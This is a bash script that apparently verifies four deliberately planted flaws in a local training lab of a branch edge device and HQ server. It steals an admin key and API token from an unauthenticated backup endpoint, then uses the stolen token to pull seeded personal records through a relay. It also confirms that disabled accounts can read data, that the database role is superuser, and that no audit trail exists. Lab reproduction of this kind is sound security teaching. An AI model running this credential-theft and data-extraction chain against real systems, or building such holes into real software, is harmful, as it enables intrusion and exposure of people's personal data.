#!/usr/bin/env bash
# main（脆弱構成）で、4つの構造上の穴がそろっていることを確かめる。
# 127.0.0.1 の自分のラボだけを対象にする。第三者のシステムへは実行しないこと。
set -euo pipefail

cd "$(dirname "$0")/.."
EDGE_PORT="${LAB_PORT:-24840}"
HQ_PORT="${LAB_HQ_PORT:-24841}"
EDGE_URL="http://127.0.0.1:${EDGE_PORT}"
HQ_URL="http://127.0.0.1:${HQ_PORT}"

TMP_DIR="$(mktemp -d)"
trap 'rm -rf "$TMP_DIR"' EXIT

echo "=== [0] Waiting for lab readiness (edge ${EDGE_URL}/ready, hq ${HQ_URL}/ready) ==="
ready_ok=0
for _ in $(seq 1 40); do
  hq_resp="$(curl -fsS -m 2 "${HQ_URL}/ready" 2>/dev/null || true)"
  edge_resp="$(curl -fsS -m 3 "${EDGE_URL}/ready" 2>/dev/null || true)"
  if python3 - "$hq_resp" "$edge_resp" <<'PY' 2>/dev/null
import json, sys
hq = json.loads(sys.argv[1]); edge = json.loads(sys.argv[2])
ok = (hq.get("service") == "jusnity-lab-d210-hq" and hq.get("contacts_seeded") == 6
      and edge.get("service") == "jusnity-lab-d210-edge" and edge.get("hq_reachable") is True)
sys.exit(0 if ok else 1)
PY
  then
    ready_ok=1
    break
  fi
  sleep 1
done
if [[ "$ready_ok" -ne 1 ]]; then
  echo "ERROR: jusnity-lab-d210 (edge/hq) did not become ready on ${EDGE_URL} / ${HQ_URL}" >&2
  exit 1
fi

pre_logs="$(docker compose exec -T db psql -U postgres -d lab_hq -t -A -c "SELECT count(*) FROM lab_pi_access_log;")"
if ! [[ "$pre_logs" =~ ^[0-9]+$ ]]; then
  echo "FAIL: could not read lab_pi_access_log count (got '${pre_logs}')" >&2
  exit 1
fi

echo "=== [1] Edge device: management backup is readable without the admin key ==="
curl -fsS -m 5 "${EDGE_URL}/mgmt/config/backup" > "$TMP_DIR/backup.json"
stolen_token="$(python3 - "$TMP_DIR/backup.json" <<'PY'
import json, pathlib, sys
d = json.loads(pathlib.Path(sys.argv[1]).read_text(encoding="utf-8"))
tok = ((d.get("config") or {}).get("site_sync_account") or {}).get("api_token", "")
if tok != "tok_svc_site_sync" or (d.get("config") or {}).get("admin_key") != "demo_edge_admin_key_change_me":
    sys.exit("FAIL: expected unauthenticated backup to disclose the site sync token and admin key")
print(tok)
PY
)"
echo "REPRODUCED [1]: unauthenticated /mgmt/config/backup disclosed the site sync account token and the admin key."

echo "=== [2] Branch edge relays any path to HQ, and the edge can reach the HQ database directly ==="
curl -fsS -m 5 -H "Authorization: Bearer ${stolen_token}" "${EDGE_URL}/relay/api/contacts" > "$TMP_DIR/relay_contacts.json"
python3 - "$TMP_DIR/relay_contacts.json" <<'PY'
import json, pathlib, sys
d = json.loads(pathlib.Path(sys.argv[1]).read_text(encoding="utf-8"))
items = d.get("items") or []
if len(items) != 6:
    sys.exit(f"FAIL: expected 6 contacts via branch edge relay, got {len(items)}")
for k in ("full_name", "postal_code", "address", "phone", "email"):
    if not all(k in x for x in items):
        sys.exit(f"FAIL: personal data field {k} missing in relayed response")
by_code = {x.get("contact_code"): x for x in items}
pc1 = by_code.get("PC-001") or {}
if pc1.get("full_name") != "山田 太郎" or pc1.get("phone") != "090-0000-0011":
    sys.exit("FAIL: expected partner PC-001 (山田 太郎, 090-0000-0011) in relayed response")
if sorted(x.get("category") for x in items) != ["employee"] * 3 + ["partner"] * 3:
    sys.exit("FAIL: expected 3 partners and 3 employees in relayed response")
print("REPRODUCED [2a]: stolen site-sync token + branch edge relay returned 6 contacts with 5 personal data fields.")
PY

db_reach="$(docker compose exec -T edge python3 -c '
import socket
try:
    socket.create_connection(("db", 5432), timeout=2).close()
    print("DB_REACHABLE")
except Exception as e:
    print("DB_BLOCKED:" + type(e).__name__)
')"
if [[ "$db_reach" != "DB_REACHABLE" ]]; then
  echo "FAIL: expected edge container to reach db:5432 on vulnerable main, got '${db_reach}'" >&2
  exit 1
fi
echo "REPRODUCED [2b]: edge device container can open TCP to the HQ database (db:5432)."

echo "=== [3] HQ server: disabled account and non-privileged roles can read personal data; DB role is superuser ==="
for tok in tok_former_contractor tok_branch_user_01 tok_svc_site_sync; do
  code="$(curl -s -o "$TMP_DIR/c_${tok}.json" -w '%{http_code}' -m 5 -H "Authorization: Bearer ${tok}" "${HQ_URL}/api/contacts")"
  if [[ "$code" != "200" ]]; then
    echo "FAIL: expected 200 for ${tok} on vulnerable main, got ${code}" >&2
    exit 1
  fi
  python3 - "$TMP_DIR/c_${tok}.json" <<'PY'
import json, pathlib, sys
d = json.loads(pathlib.Path(sys.argv[1]).read_text(encoding="utf-8"))
if d.get("count") != 6 or "090-0000-0016" not in json.dumps(d, ensure_ascii=False):
    sys.exit("FAIL: expected all 6 contacts")
PY
done
is_super="$(docker compose exec -T hq python3 -c 'import os,psycopg; c=psycopg.connect(os.environ["DATABASE_URL"]); print(c.execute("SELECT usesuper FROM pg_user WHERE usename=current_user").fetchone()[0])')"
if [[ "$is_super" != "True" ]]; then
  echo "FAIL: expected hq_app to be superuser on vulnerable main, got '${is_super}'" >&2
  exit 1
fi
echo "REPRODUCED [3]: disabled (former_contractor), branch_user and site_sync accounts all read 6 contacts; hq_app is SUPERUSER."

echo "=== [4] No audit trail for personal data access ==="
post_logs="$(docker compose exec -T db psql -U postgres -d lab_hq -t -A -c "SELECT count(*) FROM lab_pi_access_log;")"
if [[ "$post_logs" != "$pre_logs" ]]; then
  echo "FAIL: expected 0 new rows in lab_pi_access_log on vulnerable main (pre=${pre_logs}, post=${post_logs})" >&2
  exit 1
fi
echo "REPRODUCED [4]: 4 personal data reads produced 0 new rows in lab_pi_access_log."
echo "ALL VULNERABILITY REPRODUCTION CHECKS PASSED"
